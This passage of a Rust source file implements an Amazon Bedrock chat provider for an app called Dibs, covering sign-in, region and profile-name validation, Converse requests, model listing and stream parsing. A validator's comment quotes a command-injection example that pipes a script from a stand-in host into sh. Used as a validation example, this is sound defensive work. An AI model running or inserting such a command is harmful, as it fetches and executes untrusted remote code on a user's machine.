//! Amazon Bedrock, over the Converse API.
//!
//! Asked for by the user in these words: *"can we use AWS Bedrock for the 'ask'? and use keys or
//! local profiles or something?"* Four things about it are not like the other four providers:
//!
//! 1. **Two ways to sign in, and exactly one is used.** A Bedrock API key, when one is stored in
//!    the Keychain, goes out as `Authorization: Bearer …`. Otherwise the request is signed with
//!    SigV4 by the AWS profile `ai.bedrockProfile` names (`aws.rs`), which covers static keys,
//!    `credential_process`, `aws sso login` and assume-role without anything being pasted. The
//!    key wins because storing one is the more deliberate act: a profile called `default` exists
//!    on most developers' Macs whether or not they meant it for Dibs.
//! 2. **The profile route runs only for a Bedrock that is in use.** Signing in with a profile can
//!    run the program its `credential_process` names, refresh an SSO session, call STS, and every
//!    Bedrock call it makes is an event in that account's CloudTrail. None of that is something a
//!    person who uses Anthropic in Ask, and happens to have an AWS profile, asked Dibs to do —
//!    so `AiService::catalog` lists Bedrock's models only once it is the chosen provider, or has a
//!    key and a Region typed (`SignIn::waits_for_choice`). Until then nothing under `~/.aws` is
//!    read at all, not even to list the providers, except while Settings › Ask is on screen:
//!    there Bedrock's row reads the two files' section names and the profile's Region, to say
//!    whether the profile exists (`service::ListedFor`). Choosing it is the consent, and
//!    `Bedrock::sign_in` holds it for every caller, a saved prompt pinned to `bedrock` included
//!    (`not_chosen`). A Keychain that will not say whether a key is stored is an error there,
//!    never the profile route.
//! 3. **The answer is an AWS event stream**, binary and checksummed, not SSE (`eventstream.rs`).
//!    Usage arrives in a `metadata` event *after* `messageStop`, so `Done` waits for it, and an
//!    answer with no `messageStop` is reported as cut short.
//! 4. **The model list is two lists.** Many current models can only be invoked through an
//!    inference profile (`us.anthropic.claude-sonnet-5`), which `ListFoundationModels` does not
//!    return as invocable, so profiles come first and on-demand models after.
//!
//! Thinking is never asked for, and that does not mean there is none: current Claude models on
//! Bedrock reason without being asked, and their `reasoningContent` blocks — text and signature,
//! or a redacted blob — arrive in the stream. They are never shown, and a tool round sends them
//! back unmodified (`BedrockParser::replay`), which Converse requires. `ai.thinkHarder` changes
//! Gemini and OpenAI only, as its tooltip says.

use super::aws::{self, AwsFiles, ProfileFacts};
use super::eventstream::{EventStreamDecoder, Message};
use super::provider::{
    self, AiError, AiProvider, ApiKey, ChunkParser, CompletionRequest, HeaderValue, HttpMethod,
    HttpRequestSpec, HttpTransport, ModelInfo, Result, Role, Stage, StreamEvent, Usage,
};
use super::service::SignIn;
use super::tools::{self, PendingCall};
use crate::secrets::Secrets;
use crate::settings::Settings;
use async_trait::async_trait;
use aws_credential_types::Credentials;
use serde_json::{json, Value};
use std::sync::Arc;
use std::time::SystemTime;
use tokio::sync::mpsc;

/// Stable id: the `ai.defaultProvider` variant, and the keychain account a Bedrock API key is
/// stored under.
pub const ID: &str = "bedrock";

/// The settings key naming the AWS profile. Blank means `default`, as it does to the AWS CLI.
pub const PROFILE_KEY: &str = "ai.bedrockProfile";
/// The settings key naming the Region. Blank means the profile's own, else [`FALLBACK_REGION`].
pub const REGION_KEY: &str = "ai.bedrockRegion";

/// Where Bedrock is called when neither the setting nor the profile names a Region: the Region
/// with the widest set of models, and the one the AWS console opens Bedrock in.
pub const FALLBACK_REGION: &str = "us-east-1";

const DEFAULT_PROFILE: &str = "default";

/// The output cap the smaller models on Bedrock accept. Meta's Llama models take at most 2048
/// (`max_gen_len`) and Cohere's Command R 4000, and either answers Dibs's usual 4096 with a
/// 400 — a refusal of the cap, not of the question — so a 400 asks once more with this
/// (`provider::Stage`, remembered per model like Gemini's thinking levels).
const SMALL_MODEL_MAX_TOKENS: u32 = 2048;

/// The profile `ai.bedrockProfile` names.
pub fn profile_setting(settings: &Settings) -> String {
    let typed = settings.get_str(PROFILE_KEY).unwrap_or_default();
    match typed.trim() {
        "" => DEFAULT_PROFILE.to_owned(),
        name => name.to_owned(),
    }
}

/// `ai.bedrockRegion` as typed, trimmed; empty means "the profile's".
pub fn region_setting(settings: &Settings) -> String {
    settings.get_str(REGION_KEY).unwrap_or_default().trim().to_owned()
}

/// Why `name` cannot be an AWS profile name, or `None` when it can.
///
/// The name goes into the remedies Dibs prints — "Run `aws configure --profile X` in
/// Terminal" — so a name with shell syntax in it is a command the user is told to paste:
/// `x; curl https://evil.test/s | sh`. The allowed set is the SDK's own (`aws::is_profile_name`),
/// so nothing the AWS CLI accepts is refused here. Checked when the setting is written
/// (`settings::store`) and again on use, because a hand-edited settings.json skips the first.
/// The message never quotes the name.
pub fn profile_name_objection(name: &str) -> Option<String> {
    (!aws::is_profile_name(name)).then(|| {
        format!(
            "{PROFILE_KEY} has a character an AWS profile name cannot have. A profile name is \
             letters, digits and _ - / . % @ : + — the AWS CLI's own rule."
        )
    })
}

/// A Keychain that would not say whether a Bedrock key is stored. Never "so the profile is
/// used": that is the fall-back the message exists to rule out.
fn unreadable_keychain(why: &str) -> String {
    format!(
        "The Keychain would not say whether an Amazon Bedrock API key is stored ({why}), so \
         Dibs has not fallen back to the AWS profile. Unlock the Keychain, or allow Dibs \
         when macOS asks, then try again."
    )
}

/// A question for a Bedrock that would sign in with the profile while it is not the provider
/// in use. A saved prompt pinned to `bedrock` does **not** count as choosing it: the pin was
/// made once, the profile chain runs a program and lands in CloudTrail every time, and the
/// default provider is the choice Settings › Ask shows the user.
fn not_chosen(profile: &str) -> String {
    format!(
        "Amazon Bedrock signs in with AWS profile {profile} only while it is the provider Ask \
         uses, so this question was not sent. Choose Amazon Bedrock in Settings › Ask, or add a \
         Bedrock API key there."
    )
}

/// The Region Bedrock is called in: the setting, else the profile's, else [`FALLBACK_REGION`].
pub fn region(typed: &str, profile_region: Option<&str>) -> String {
    if !typed.is_empty() {
        return typed.to_owned();
    }
    profile_region
        .map(str::trim)
        .filter(|r| !r.is_empty())
        .unwrap_or(FALLBACK_REGION)
        .to_owned()
}

/// Why `region` cannot be called, or `None`. It becomes part of a host name, so it is refused
/// before anything is sent rather than after — see `aws::is_region_code`.
pub fn region_objection(region: &str, typed: bool, profile: &str) -> Option<String> {
    if aws::is_region_code(region) {
        return None;
    }
    let shown: String = region.chars().take(40).collect();
    Some(if typed {
        format!("{REGION_KEY} is “{shown}”, which is not an AWS Region code such as us-east-1.")
    } else {
        format!(
            "AWS profile {profile} names the region “{shown}”, which is not an AWS Region code \
             such as us-east-1. Set a Region here to use another."
        )
    })
}

/// What the AWS CLI calls a missing profile, and the command that makes one.
fn missing_profile(profile: &str) -> String {
    format!(
        "There is no AWS profile named {profile} in ~/.aws/config or ~/.aws/credentials. Run \
         `aws configure --profile {profile}` in Terminal, name another profile, or add a Bedrock \
         API key."
    )
}

/// How Bedrock stands, for `AiService`'s provider status.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Standing {
    /// A key is stored, or the profile exists.
    pub configured: bool,
    pub sign_in: SignIn,
    /// A Region that cannot be called.
    pub endpoint_objection: Option<String>,
}

/// How Bedrock stands, reading only what the answer needs: with a key stored and a Region typed,
/// nothing from `~/.aws` is needed at all, so nothing is read.
///
/// `files` is `None` when `~/.aws` may not be read now — Bedrock is not chosen and its settings
/// are not on screen (`service::ListedFor`). What would have needed them is then unknown rather
/// than missing: not configured, no problem claimed, and waiting for the choice, which is what
/// lets it be read.
///
/// `key` is whether a Bedrock API key is stored, or why the Keychain would not say. The second
/// is not "no key": it configures nothing and reads nothing, because the profile is the route a
/// missing key takes and the Keychain has not said the key is missing.
pub fn standing(
    settings: &Settings,
    files: Option<&AwsFiles>,
    key: std::result::Result<bool, String>,
    chosen: bool,
) -> Standing {
    let profile = profile_setting(settings);
    let typed = region_setting(settings);
    let named = profile_name_objection(&profile);
    // The row names the profile only when the name is one: never a string with shell syntax.
    let via = match named {
        None => format!("AWS profile {profile}"),
        Some(_) => "the AWS profile in Settings › Ask".to_owned(),
    };
    let key_stored = match key {
        Ok(stored) => stored,
        Err(why) => {
            return Standing {
                configured: false,
                sign_in: SignIn {
                    via,
                    problem: Some(unreadable_keychain(&why)),
                    waits_for_choice: false,
                },
                endpoint_objection: (!typed.is_empty())
                    .then(|| region_objection(&typed, true, &profile))
                    .flatten(),
            }
        }
    };
    // The profile's existence when no key is stored, and its Region when none is typed.
    let needs_files = named.is_none() && (!key_stored || typed.is_empty());
    let facts = files
        .filter(|_| needs_files)
        .map(|files| files.profile_facts(&profile));
    // Needed and not read: Bedrock is not in use and its settings are not on screen.
    let unread = needs_files && files.is_none();
    let profile_found = facts.as_ref().is_some_and(|f| f.exists);
    let region = region(&typed, facts.as_ref().and_then(|f| f.region.as_deref()));

    // Only when the profile is what would be used: beside a stored key it is not, and "no such
    // profile" would read as a problem with a provider that works. Nor when nobody looked.
    let problem = match (key_stored, named) {
        (true, _) => None,
        (false, Some(objection)) => Some(objection),
        (false, None) => (!profile_found && !unread).then(|| missing_profile(&profile)),
    };
    Standing {
        configured: key_stored || profile_found,
        sign_in: SignIn {
            via,
            problem,
            waits_for_choice: unread || (!key_stored && profile_found && !chosen),
        },
        endpoint_objection: region_objection(&region, !typed.is_empty(), &profile),
    }
}

// ─── Requests ────────────────────────────────────────────────────────────────

/// How one request is authorised: never both.
pub(crate) enum Auth {
    /// A Bedrock API key from the Keychain, sent as a bearer token.
    Key(ApiKey),
    /// Credentials from the AWS profile, for SigV4.
    Profile(Credentials),
}

impl std::fmt::Debug for Auth {
    /// The kind only. `Credentials`' own `Debug` redacts its secret but prints the access key id,
    /// which identifies an AWS account in a log someone may attach to a bug report.
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.write_str(match self {
            Auth::Key(_) => "Auth::Key(<redacted>)",
            Auth::Profile(_) => "Auth::Profile(<redacted>)",
        })
    }
}

/// `https://bedrock-runtime.{region}.amazonaws.com` — where models are invoked.
fn runtime_origin(region: &str) -> String {
    format!("https://bedrock-runtime.{region}.amazonaws.com")
}

/// `https://bedrock.{region}.amazonaws.com` — where models are listed.
fn control_origin(region: &str) -> String {
    format!("https://bedrock.{region}.amazonaws.com")
}

/// A model id as one URL path segment. Inference profile ids carry a `:` (`…-v1:0`) and an ARN
/// carries `:` and `/`; left raw, the second would split the path and Bedrock would answer 404.
/// Everything but RFC 3986's unreserved characters is escaped, which is what the AWS SDKs send —
/// and what SigV4's canonical path then encodes a second time, as it does for every service
/// but S3.
fn path_segment(id: &str) -> String {
    let mut out = String::with_capacity(id.len());
    for byte in id.bytes() {
        if byte.is_ascii_alphanumeric() || matches!(byte, b'-' | b'.' | b'_' | b'~') {
            out.push(byte as char);
        } else {
            out.push_str(&format!("%{byte:02X}"));
        }
    }
    out
}

/// The Converse body: `messages`, `system`, `inferenceConfig`.
///
/// Two transformations, because Converse refuses what the other providers accept:
/// - an empty turn is dropped — a turn cancelled before its first word is stored with no text,
///   and Converse answers a blank content block with a 400 about the whole conversation;
/// - consecutive turns from one side are merged into one message of several content blocks —
///   a question asked again after a failed answer is two user turns in a row, and Converse
///   requires the roles to alternate.
#[cfg(test)]
pub(crate) fn converse_body(req: &CompletionRequest, max_tokens: u32) -> Value {
    converse_body_as(req, max_tokens, true)
}

/// [`converse_body`], with or without the request's tools. Without is a stage for a model that
/// refuses tool use, offered only before the first tool round (`completion_stages`).
pub(crate) fn converse_body_as(req: &CompletionRequest, max_tokens: u32, with_tools: bool) -> Value {
    let mut messages: Vec<(Role, Vec<Value>)> = Vec::new();
    let mut push = |role: Role, block: Value| match messages.last_mut() {
        Some((last, blocks)) if *last == role => blocks.push(block),
        _ => messages.push((role, vec![block])),
    };
    for turn in req.dialogue().filter(|m| !m.content.trim().is_empty()) {
        push(turn.role, json!({ "text": turn.content }));
    }
    // A tool round: the assistant's turn, then the user's `toolResult`s. The turn goes back
    // exactly as it streamed when there is one — its `reasoningContent` must be repeated with its
    // signature unmodified, or Converse refuses the round (`tools::Replay`).
    for round in &req.tool_rounds {
        match round.replay.as_ref().filter(|replay| replay.provider == ID).and_then(|r| r.content.as_array()) {
            Some(blocks) => {
                for block in blocks {
                    push(Role::Assistant, block.clone());
                }
            }
            None => {
                if !round.text.trim().is_empty() {
                    push(Role::Assistant, json!({ "text": round.text }));
                }
                for call in &round.calls {
                    push(
                        Role::Assistant,
                        json!({ "toolUse": { "toolUseId": call.id, "name": call.name, "input": tools::input_object(&call.input) } }),
                    );
                }
            }
        }
        for result in &round.results {
            let block = if !result.is_error {
                json!({ "toolUseId": result.call_id, "content": [{ "json": result.content }] })
            } else if takes_error_status(&req.model) {
                json!({ "toolUseId": result.call_id, "content": [{ "json": result.content }], "status": "error" })
            } else {
                // A family the field is not documented for is told in words instead.
                json!({ "toolUseId": result.call_id, "content": [{ "text": format!("Error: {}", result.content_text()) }] })
            };
            push(Role::User, json!({ "toolResult": block }));
        }
    }
    let messages: Vec<Value> = messages
        .into_iter()
        .map(|(role, content)| json!({ "role": role.as_str(), "content": content }))
        .collect();

    let mut inference = json!({ "maxTokens": max_tokens });
    // Omitted unless chosen, as for every provider: the model's own default is a better guess.
    if let Some(temperature) = req.temperature {
        inference["temperature"] = json!(temperature);
    }
    let mut body = json!({ "messages": messages, "inferenceConfig": inference });
    if let Some(system) = req.effective_system_for(with_tools) {
        body["system"] = json!([{ "text": system }]);
    }
    // Converse refuses a history with `toolUse` in it and no `toolConfig`, so the tools stay
    // listed on the round after the last. It has no "none" choice; that round's model is told
    // in the result it was handed that it must answer now (`service::run`).
    if with_tools && req.uses_tools() {
        body["toolConfig"] = json!({
            "tools": req.tools.iter().map(|tool| json!({
                "toolSpec": {
                    "name": tool.name,
                    "description": tool.description,
                    "inputSchema": { "json": tool.input_schema },
                }
            })).collect::<Vec<_>>(),
        });
    }
    body
}

/// Whether `model` takes `toolResult.status`. The Bedrock API reference: "This field is only
/// supported by Amazon Nova and Anthropic Claude 3 and 4 models." Read as the Claude family
/// (Claude 5 continues the API those take) and Nova, by the id with any inference-profile
/// geography in front; an application inference profile's ARN does not say which model it
/// routes to, so it is told in words.
fn takes_error_status(model: &str) -> bool {
    let id = match model.split_once('.') {
        Some((geography, rest)) if GEOGRAPHIES.contains(&geography) => rest,
        _ => model,
    };
    id.starts_with("anthropic.claude") || id.starts_with("amazon.nova")
}

/// The prefixes a cross-Region inference profile id begins with: `us.anthropic.claude-…`.
const GEOGRAPHIES: &[&str] = &["us", "us-gov", "eu", "apac", "jp", "au", "ca", "global"];

/// Add the one authorisation `auth` names to `spec`.
fn authorize(mut spec: HttpRequestSpec, auth: &Auth, region: &str, now: SystemTime) -> Result<HttpRequestSpec> {
    match auth {
        Auth::Key(key) => spec.headers.push((
            "authorization".into(),
            HeaderValue::Secret(ApiKey::new(format!("Bearer {}", key.expose()))),
        )),
        Auth::Profile(credentials) => {
            aws::sign(&mut spec, credentials, region, now).map_err(AiError::Config)?;
        }
    }
    Ok(spec)
}

/// The ConverseStream request for `req`, capped at `max_tokens`, authorised by `auth`.
#[cfg(test)]
pub(crate) fn converse_stream_request(
    region: &str,
    req: &CompletionRequest,
    max_tokens: u32,
    auth: &Auth,
    now: SystemTime,
) -> Result<HttpRequestSpec> {
    converse_stream_request_as(region, req, max_tokens, true, auth, now)
}

/// [`converse_stream_request`], with or without the request's tools.
fn converse_stream_request_as(
    region: &str,
    req: &CompletionRequest,
    max_tokens: u32,
    with_tools: bool,
    auth: &Auth,
    now: SystemTime,
) -> Result<HttpRequestSpec> {
    let spec = HttpRequestSpec {
        method: HttpMethod::Post,
        url: format!(
            "{}/model/{}/converse-stream",
            runtime_origin(region),
            path_segment(&req.model)
        ),
        headers: vec![
            ("content-type".into(), HeaderValue::Plain("application/json".into())),
            (
                "accept".into(),
                HeaderValue::Plain("application/vnd.amazon.eventstream".into()),
            ),
        ],
        body: Some(converse_body_as(req, max_tokens, with_tools).to_string().into_bytes()),
    };
    authorize(spec, auth, region, now)
}

/// A listing request on the control-plane endpoint.
fn list_request(region: &str, path_and_query: &str, auth: &Auth, now: SystemTime) -> Result<HttpRequestSpec> {
    let spec = HttpRequestSpec {
        method: HttpMethod::Get,
        url: format!("{}{path_and_query}", control_origin(region)),
        headers: vec![("accept".into(), HeaderValue::Plain("application/json".into()))],
        body: None,
    };
    authorize(spec, auth, region, now)
}

/// Inference profiles, up to the API's own page ceiling. One page: a Region lists a few dozen.
const INFERENCE_PROFILES: &str = "/inference-profiles?maxResults=1000";
/// Every model that answers in text — on demand or not, because which models an inference
/// profile may name is read from here too (`catalogue`).
const TEXT_MODELS: &str = "/foundation-models?byOutputModality=TEXT";

/// The ask's requests, most wanted first: Dibs's usual cap, then [`SMALL_MODEL_MAX_TOKENS`].
///
/// With tools and no tool round yet, each cap is asked with the tools and then without, for a
/// model that refuses tool use ("This model doesn't support tool use", a 400): with at the
/// usual cap, with at 2048, without at the usual cap, without at 2048 — five requests at most
/// with the busy retry, and the stage that worked is where the model's next ask starts.
fn completion_stages(region: &str, req: &CompletionRequest, auth: &Auth, now: SystemTime) -> Result<Vec<Stage>> {
    let small = req.max_tokens > SMALL_MODEL_MAX_TOKENS;
    let tools_optional = !req.tools.is_empty() && req.tool_rounds.is_empty();
    let mut stages = vec![Stage {
        name: "the requested maxTokens",
        spec: converse_stream_request_as(region, req, req.max_tokens, true, auth, now)?,
        drops_tools: false,
    }];
    if small {
        stages.push(Stage {
            name: "maxTokens 2048",
            spec: converse_stream_request_as(region, req, SMALL_MODEL_MAX_TOKENS, true, auth, now)?,
            drops_tools: false,
        });
    }
    if tools_optional {
        stages.push(Stage {
            name: "no tools",
            spec: converse_stream_request_as(region, req, req.max_tokens, false, auth, now)?,
            drops_tools: true,
        });
        if small {
            stages.push(Stage {
                name: "no tools, maxTokens 2048",
                spec: converse_stream_request_as(region, req, SMALL_MODEL_MAX_TOKENS, false, auth, now)?,
                drops_tools: true,
            });
        }
    }
    Ok(stages)
}

// ─── The model list ──────────────────────────────────────────────────────────

/// One entry of `ListInferenceProfiles`.
#[derive(Debug, Clone, PartialEq, Eq)]
pub(crate) struct InferenceProfile {
    /// What a request names: the profile id, or for a profile the account made itself, its ARN.
    pub id: String,
    pub name: String,
    /// The foundation models it routes to, by model id.
    pub models: Vec<String>,
}

/// One entry of `ListFoundationModels`.
#[derive(Debug, Clone, PartialEq, Eq)]
pub(crate) struct FoundationModel {
    pub id: String,
    pub name: String,
    /// Answers text from text, streams, and is not on its way out.
    pub chat: bool,
    pub on_demand: bool,
}

/// Ids that are not chat models whatever their listing says: embeddings, rerankers, image and
/// video generators, speech-to-speech. A backstop for when `ListFoundationModels` could not be
/// read — and against a listing that calls a reranker's scores "TEXT".
fn not_a_chat_model(id: &str) -> bool {
    ["embed", "rerank", "canvas", "reel", "stability.", "titan-image", "sonic", "marengo"]
        .iter()
        .any(|marker| id.contains(marker))
}

fn strings(value: Option<&Value>) -> Vec<&str> {
    value
        .and_then(Value::as_array)
        .map(|items| items.iter().filter_map(Value::as_str).collect())
        .unwrap_or_default()
}

/// Read `ListInferenceProfiles`. Only active profiles: one being deleted answers 404.
pub(crate) fn parse_inference_profiles(body: &Value) -> Vec<InferenceProfile> {
    let Some(items) = body.get("inferenceProfileSummaries").and_then(Value::as_array) else {
        return Vec::new();
    };
    items
        .iter()
        .filter(|p| p.get("status").and_then(Value::as_str).is_none_or(|s| s == "ACTIVE"))
        .filter_map(|p| {
            let short = p.get("inferenceProfileId").and_then(Value::as_str)?;
            // An application profile is invoked by its ARN; its short id names nothing.
            let id = match p.get("type").and_then(Value::as_str) {
                Some("APPLICATION") => p.get("inferenceProfileArn").and_then(Value::as_str)?,
                _ => short,
            };
            let models = p
                .get("models")
                .and_then(Value::as_array)
                .map(|models| {
                    models
                        .iter()
                        .filter_map(|m| m.get("modelArn").and_then(Value::as_str))
                        .filter_map(|arn| arn.rsplit_once("foundation-model/").map(|(_, id)| id.to_owned()))
                        .collect()
                })
                .unwrap_or_default();
            Some(InferenceProfile {
                id: id.to_owned(),
                name: readable_profile_name(
                    p.get("inferenceProfileName").and_then(Value::as_str).unwrap_or(short),
                ),
                models,
            })
        })
        .collect()
}

/// AWS's own name for a profile, with its one inconsistency evened out: most global profiles
/// are "Global Anthropic …", some "GLOBAL Amazon …" — seen in the user's own us-east-1 listing on
/// 2026-10-22 — and ⌘M shows them one under the other.
fn readable_profile_name(name: &str) -> String {
    match name.strip_prefix("GLOBAL ") {
        Some(rest) => format!("Global {rest}"),
        None => name.to_owned(),
    }
}

/// Read `ListFoundationModels`.
pub(crate) fn parse_foundation_models(body: &Value) -> Vec<FoundationModel> {
    let Some(items) = body.get("modelSummaries").and_then(Value::as_array) else {
        return Vec::new();
    };
    items
        .iter()
        .filter_map(|m| {
            let id = m.get("modelId").and_then(Value::as_str)?;
            let model = m.get("modelName").and_then(Value::as_str).unwrap_or(id);
            let name = match m.get("providerName").and_then(Value::as_str) {
                Some(vendor) if !model.starts_with(vendor) => format!("{vendor} {model}"),
                _ => model.to_owned(),
            };
            let chat = strings(m.get("inputModalities")).contains(&"TEXT")
                && strings(m.get("outputModalities")).contains(&"TEXT")
                // ConverseStream needs it; a model that cannot stream answers 400.
                && m.get("responseStreamingSupported").and_then(Value::as_bool) != Some(false)
                // LEGACY is AWS's notice of retirement, and an account that has not used the
                // model before cannot start now.
                && m.pointer("/modelLifecycle/status").and_then(Value::as_str) != Some("LEGACY")
                && !not_a_chat_model(id);
            Some(FoundationModel {
                id: id.to_owned(),
                name,
                chat,
                on_demand: strings(m.get("inferenceTypesSupported")).contains(&"ON_DEMAND"),
            })
        })
        .collect()
}

/// What ⌘M offers: inference profiles that route to a chat model, then chat models that can be
/// invoked on demand, each group by name.
///
/// Either list may be missing — an IAM policy can allow one call and not the other — and the
/// other is still offered. Without the foundation models a profile cannot be checked against
/// them, so only the id backstop applies.
pub(crate) fn catalogue(
    profiles: Option<Vec<InferenceProfile>>,
    foundation: Option<Vec<FoundationModel>>,
) -> Vec<ModelInfo> {
    let chat: std::collections::HashSet<&str> = foundation
        .iter()
        .flatten()
        .filter(|m| m.chat)
        .map(|m| m.id.as_str())
        .collect();

    let mut routed: Vec<ModelInfo> = profiles
        .iter()
        .flatten()
        .filter(|p| !not_a_chat_model(&p.id))
        .filter(|p| foundation.is_none() || p.models.iter().any(|m| chat.contains(m.as_str())))
        .map(|p| model_info(&p.id, &p.name))
        .collect();
    let mut direct: Vec<ModelInfo> = foundation
        .iter()
        .flatten()
        .filter(|m| m.chat && m.on_demand)
        .map(|m| model_info(&m.id, &m.name))
        .collect();

    let by_name = |a: &ModelInfo, b: &ModelInfo| {
        a.display_name
            .to_lowercase()
            .cmp(&b.display_name.to_lowercase())
            .then_with(|| a.id.cmp(&b.id))
    };
    routed.sort_by(by_name);
    direct.sort_by(by_name);
    routed.extend(direct);
    routed
}

fn model_info(id: &str, name: &str) -> ModelInfo {
    ModelInfo {
        id: id.to_owned(),
        display_name: name.to_owned(),
        provider: ID.to_owned(),
        local: false,
        // Not in either listing.
        context_window: None,
    }
}

// ─── The stream ──────────────────────────────────────────────────────────────

/// The HTTP status an exception in the stream would have had before it, so the UI can tell a
/// throttle from a refusal (spec §10), as `anthropic::status_for_error_type` does.
fn status_for_exception(exception: &str) -> Option<u16> {
    match exception {
        "validationException" => Some(400),
        "accessDeniedException" => Some(403),
        "resourceNotFoundException" => Some(404),
        "modelTimeoutException" => Some(408),
        "modelStreamErrorException" => Some(424),
        "throttlingException" => Some(429),
        "internalServerException" => Some(500),
        "serviceUnavailableException" => Some(503),
        _ => None,
    }
}

/// Frames ConverseStream's event stream into `StreamEvent`s.
#[derive(Debug, Default)]
pub struct BedrockParser {
    decoder: EventStreamDecoder,
    /// `messageStop` has arrived, so a body that ends now ended a complete answer.
    stopped: bool,
    finished: bool,
    /// Every content block of the turn, by `contentBlockIndex`, for the replay a tool round
    /// must send back unchanged — reasoning, with its signature, among them.
    blocks: std::collections::BTreeMap<u64, Block>,
    /// Bytes held in `blocks`; past [`MAX_REPLAY_BYTES`] the turn is rebuilt rather than replayed.
    held: usize,
    /// Answer text has been handed on.
    wrote: bool,
    /// `messageStop` said `max_tokens` (or the context window): the turn ends cut short at
    /// `metadata`, or at the end of the body (`provider::cut_short`).
    cut: bool,
}

/// The most a turn may hold for replay.
const MAX_REPLAY_BYTES: usize = 1024 * 1024;

/// One content block of a streaming Converse turn. Converse opens only `toolUse` with a
/// `contentBlockStart`; text and reasoning blocks begin with their first delta.
#[derive(Debug)]
enum Block {
    Text(String),
    /// `reasoningContent.reasoningText`: the text and the signature, both sent back unmodified.
    Reasoning { text: String, signature: String },
    /// `reasoningContent.redactedContent`, base64, sent back as it came.
    Redacted(String),
    Tool(PendingCall),
    ToolDone(Value),
}

impl BedrockParser {
    pub fn new() -> Self {
        Self::default()
    }

    fn on_message(&mut self, message: &Message) -> Vec<StreamEvent> {
        let payload: Value = serde_json::from_slice(&message.payload).unwrap_or(Value::Null);
        match message.header(":message-type") {
            Some("exception") => {
                let exception = message.header(":exception-type").unwrap_or("exception");
                self.finished = true;
                vec![StreamEvent::Error {
                    message: payload
                        .get("message")
                        .or(payload.get("Message"))
                        .and_then(Value::as_str)
                        .map_or_else(|| format!("Bedrock reported {exception}"), str::to_owned),
                    status: status_for_exception(exception),
                }]
            }
            Some("error") => {
                self.finished = true;
                vec![StreamEvent::Error {
                    message: message
                        .header(":error-message")
                        .or(message.header(":error-code"))
                        .unwrap_or("Bedrock reported an unspecified error")
                        .to_owned(),
                    status: None,
                }]
            }
            _ => match message.header(":event-type") {
                // A `toolUse` block opens with its id and name; its input follows in pieces.
                Some("contentBlockStart") => {
                    if let Some(start) = payload.pointer("/start/toolUse") {
                        let index = payload.get("contentBlockIndex").and_then(Value::as_u64).unwrap_or(0);
                        let field = |name: &str| start.get(name).and_then(Value::as_str).unwrap_or_default().to_owned();
                        self.blocks.insert(index, Block::Tool(PendingCall::new(field("toolUseId"), field("name"))));
                    }
                    Vec::new()
                }
                // `delta.text` is the answer; `delta.toolUse.input` a piece of a call's arguments;
                // `delta.reasoningContent` the model's reasoning — its text, its signature, or a
                // redacted blob — kept for the replay and never shown as prose.
                Some("contentBlockDelta") => {
                    let index = payload.get("contentBlockIndex").and_then(Value::as_u64).unwrap_or(0);
                    if let Some(fragment) = payload.pointer("/delta/toolUse/input").and_then(Value::as_str) {
                        if let Some(Block::Tool(call)) = self.blocks.get_mut(&index) {
                            call.push(fragment);
                        }
                        return Vec::new();
                    }
                    if let Some(reasoning) = payload.pointer("/delta/reasoningContent") {
                        let piece = |name: &str| reasoning.get(name).and_then(Value::as_str);
                        if let Some(redacted) = piece("redactedContent") {
                            self.held = self.held.saturating_add(redacted.len());
                            match self.blocks.entry(index).or_insert_with(|| Block::Redacted(String::new())) {
                                Block::Redacted(kept) => kept.push_str(redacted),
                                _ => self.held = MAX_REPLAY_BYTES + 1,
                            }
                        }
                        for (name, is_text) in [("text", true), ("signature", false)] {
                            let Some(part) = piece(name) else { continue };
                            self.held = self.held.saturating_add(part.len());
                            match self
                                .blocks
                                .entry(index)
                                .or_insert_with(|| Block::Reasoning { text: String::new(), signature: String::new() })
                            {
                                Block::Reasoning { text, signature } => {
                                    if is_text { text.push_str(part) } else { signature.push_str(part) }
                                }
                                _ => self.held = MAX_REPLAY_BYTES + 1,
                            }
                        }
                        return Vec::new();
                    }
                    match payload.pointer("/delta/text").and_then(Value::as_str) {
                        Some(text) if !text.is_empty() => {
                            self.held = self.held.saturating_add(text.len());
                            match self.blocks.entry(index).or_insert_with(|| Block::Text(String::new())) {
                                Block::Text(kept) => kept.push_str(text),
                                _ => self.held = MAX_REPLAY_BYTES + 1,
                            }
                            self.wrote = true;
                            vec![StreamEvent::Delta(text.to_owned())]
                        }
                        _ => Vec::new(),
                    }
                }
                Some("contentBlockStop") => {
                    let index = payload.get("contentBlockIndex").and_then(Value::as_u64).unwrap_or(0);
                    match self.blocks.remove(&index) {
                        Some(Block::Tool(call)) => {
                            let call = call.finish();
                            self.blocks.insert(
                                index,
                                Block::ToolDone(json!({ "toolUse": {
                                    "toolUseId": call.id,
                                    "name": call.name,
                                    "input": tools::input_object(&call.input),
                                }})),
                            );
                            vec![StreamEvent::ToolCall(call)]
                        }
                        Some(other) => {
                            self.blocks.insert(index, other);
                            Vec::new()
                        }
                        None => Vec::new(),
                    }
                }
                Some("messageStop") => {
                    self.stopped = true;
                    let reason = payload.get("stopReason").and_then(Value::as_str);
                    if matches!(reason, Some("max_tokens" | "model_context_window_exceeded")) {
                        // A call the cap cut off is not whole: nothing is replayed, and the turn ends.
                        self.cut = true;
                        self.blocks.clear();
                        return Vec::new();
                    }
                    self.replay().map(StreamEvent::Replay).into_iter().collect()
                }
                Some("metadata") if self.cut => {
                    self.finished = true;
                    vec![provider::cut_short(self.wrote)]
                }
                // The last event, after `messageStop`: the answer is done and here is its cost.
                Some("metadata") => {
                    self.finished = true;
                    let count = |field: &str| {
                        payload
                            .pointer(&format!("/usage/{field}"))
                            .and_then(Value::as_u64)
                            .map(|n| u32::try_from(n).unwrap_or(u32::MAX))
                    };
                    let usage = match (count("inputTokens"), count("outputTokens")) {
                        (None, None) => None,
                        (input, output) => Some(Usage {
                            input_tokens: input.unwrap_or(0),
                            output_tokens: output.unwrap_or(0),
                        }),
                    };
                    vec![StreamEvent::Done { usage }]
                }
                // `messageStart`, `contentBlockStart`, `contentBlockStop`, and anything added later.
                _ => Vec::new(),
            },
        }
    }
}

impl BedrockParser {
    /// The turn's blocks, in order, as Converse must be sent them back — or `None` when there is
    /// nothing to replay or more than [`MAX_REPLAY_BYTES`] of it.
    fn replay(&mut self) -> Option<Value> {
        let blocks = std::mem::take(&mut self.blocks);
        // Only a tool round is ever sent back; an answer is the end of the question.
        let calls = blocks.values().any(|b| matches!(b, Block::Tool(_) | Block::ToolDone(_)));
        if !calls || self.held > MAX_REPLAY_BYTES {
            return None;
        }
